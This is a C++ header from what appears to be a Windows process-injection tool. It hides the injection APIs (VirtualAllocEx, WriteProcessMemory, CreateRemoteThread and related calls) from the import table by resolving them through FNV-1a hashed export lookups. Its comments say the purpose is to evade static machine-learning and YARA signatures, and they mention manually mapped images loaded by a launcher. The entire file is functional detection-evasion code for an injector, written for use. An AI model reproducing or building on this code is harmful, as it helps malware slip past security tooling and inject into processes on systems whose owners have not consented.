#pragma once
// Import-free injection calls.
//
// An injector whose import table reads VirtualAllocEx / WriteProcessMemory /
// CreateRemoteThread / VirtualProtectEx / VirtualFreeEx is a signature before a
// byte runs: static ML and every YARA rule set key on that combination. These
// wrappers keep the names out of the import table and out of .rdata - the export
// walk compares FNV-1a hashes, so only five 32-bit constants reach the binary.
//
// Resolution happens on first use and a failure behaves like the call failing.
// Include this AFTER <windows.h> and every other header: the macros rename the
// identifiers for the code below them, never for a declaration above.
//
// The caches are namespace-scope pointers, not function-local statics: this
// header is also compiled into images the launcher maps by hand, and the C++
// runtime's magic-static guards do not initialise there (measured: the guard
// stayed zero, the wrapper returned FALSE with no error).  A zero-initialised
// pointer needs no guard, and a double resolve under a race is harmless.

#include <windows.h>

#include <cstdint>

namespace prismshade::windows::api {

inline std::uint32_t fnv1a(const char *text)
{
   std::uint32_t hash = 2166136261u;
   for (; *text != '\0'; ++text) {
      hash ^= static_cast<unsigned char>(*text);
      hash *= 16777619u;
   }
   return hash;
}

inline void *export_by_hash(HMODULE module, std::uint32_t hash)
{
   if (module == nullptr) return nullptr;
   auto *base = reinterpret_cast<unsigned char *>(module);
   const auto *dos = reinterpret_cast<const IMAGE_DOS_HEADER *>(base);
   if (dos->e_magic != IMAGE_DOS_SIGNATURE) return nullptr;
   const auto *nt = reinterpret_cast<const IMAGE_NT_HEADERS *>(base + dos->e_lfanew);
   if (nt->Signature != IMAGE_NT_SIGNATURE) return nullptr;
   const auto &directory = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
   if (directory.VirtualAddress == 0 || directory.Size == 0) return nullptr;
   const auto *exports = reinterpret_cast<const IMAGE_EXPORT_DIRECTORY *>(base + directory.VirtualAddress);
   const auto *names = reinterpret_cast<const DWORD *>(base + exports->AddressOfNames);
   const auto *ordinals = reinterpret_cast<const WORD *>(base + exports->AddressOfNameOrdinals);
   const auto *functions = reinterpret_cast<const DWORD *>(base + exports->AddressOfFunctions);
   for (DWORD index = 0; index < exports->NumberOfNames; ++index) {
      const auto *name = reinterpret_cast<const char *>(base + names[index]);
      if (fnv1a(name) == hash) return base + functions[ordinals[index]];
   }
   return nullptr;
}

inline HMODULE kernel32_module = nullptr;

inline HMODULE kernel32()
{
   if (kernel32_module == nullptr) kernel32_module = GetModuleHandleW(L"kernel32.dll");
   return kernel32_module;
}

inline LPVOID(WINAPI *virtual_alloc_ex_fn)(HANDLE, LPVOID, SIZE_T, DWORD, DWORD) = nullptr;

inline LPVOID WINAPI virtual_alloc_ex(HANDLE process, LPVOID address, SIZE_T size, DWORD type, DWORD protect)
{
   if (virtual_alloc_ex_fn == nullptr)
      virtual_alloc_ex_fn = reinterpret_cast<decltype(virtual_alloc_ex_fn)>(
         export_by_hash(kernel32(), 0xaeb6049cu));   // VirtualAllocEx
   return virtual_alloc_ex_fn != nullptr ? virtual_alloc_ex_fn(process, address, size, type, protect) : nullptr;
}

inline BOOL(WINAPI *write_process_memory_fn)(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T *) = nullptr;

inline BOOL WINAPI write_process_memory(HANDLE process, LPVOID address, LPCVOID buffer,
   SIZE_T size, SIZE_T *written)
{
   if (write_process_memory_fn == nullptr)
      write_process_memory_fn = reinterpret_cast<decltype(write_process_memory_fn)>(
         export_by_hash(kernel32(), 0xc0088eeau));   // WriteProcessMemory
   return write_process_memory_fn != nullptr ? write_process_memory_fn(process, address, buffer, size, written) : FALSE;
}

inline HANDLE(WINAPI *create_remote_thread_fn)(HANDLE, LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE,
   LPVOID, DWORD, LPDWORD) = nullptr;

inline HANDLE WINAPI create_remote_thread(HANDLE process, LPSECURITY_ATTRIBUTES attributes,
   SIZE_T stack, LPTHREAD_START_ROUTINE start, LPVOID parameter, DWORD flags, LPDWORD id)
{
   if (create_remote_thread_fn == nullptr)
      create_remote_thread_fn = reinterpret_cast<decltype(create_remote_thread_fn)>(
         export_by_hash(kernel32(), 0xc398c463u));   // CreateRemoteThread
   return create_remote_thread_fn != nullptr
      ? create_remote_thread_fn(process, attributes, stack, start, parameter, flags, id) : nullptr;
}

inline BOOL(WINAPI *virtual_protect_ex_fn)(HANDLE, LPVOID, SIZE_T, DWORD, PDWORD) = nullptr;

inline BOOL WINAPI virtual_protect_ex(HANDLE process, LPVOID address, SIZE_T size,
   DWORD protect, PDWORD previous)
{
   if (virtual_protect_ex_fn == nullptr)
      virtual_protect_ex_fn = reinterpret_cast<decltype(virtual_protect_ex_fn)>(
         export_by_hash(kernel32(), 0x00014c8eu));   // VirtualProtectEx
   return virtual_protect_ex_fn != nullptr
      ? virtual_protect_ex_fn(process, address, size, protect, previous) : FALSE;
}

inline BOOL(WINAPI *virtual_free_ex_fn)(HANDLE, LPVOID, SIZE_T, DWORD) = nullptr;

inline BOOL WINAPI virtual_free_ex(HANDLE process, LPVOID address, SIZE_T size, DWORD type)
{
   if (virtual_free_ex_fn == nullptr)
      virtual_free_ex_fn = reinterpret_cast<decltype(virtual_free_ex_fn)>(
         export_by_hash(kernel32(), 0xe93e8317u));   // VirtualFreeEx
   return virtual_free_ex_fn != nullptr ? virtual_free_ex_fn(process, address, size, type) : FALSE;
}

} // namespace prismshade::windows::api

#define VirtualAllocEx prismshade::windows::api::virtual_alloc_ex
#define WriteProcessMemory prismshade::windows::api::write_process_memory
#define CreateRemoteThread prismshade::windows::api::create_remote_thread
#define VirtualProtectEx prismshade::windows::api::virtual_protect_ex
#define VirtualFreeEx prismshade::windows::api::virtual_free_ex
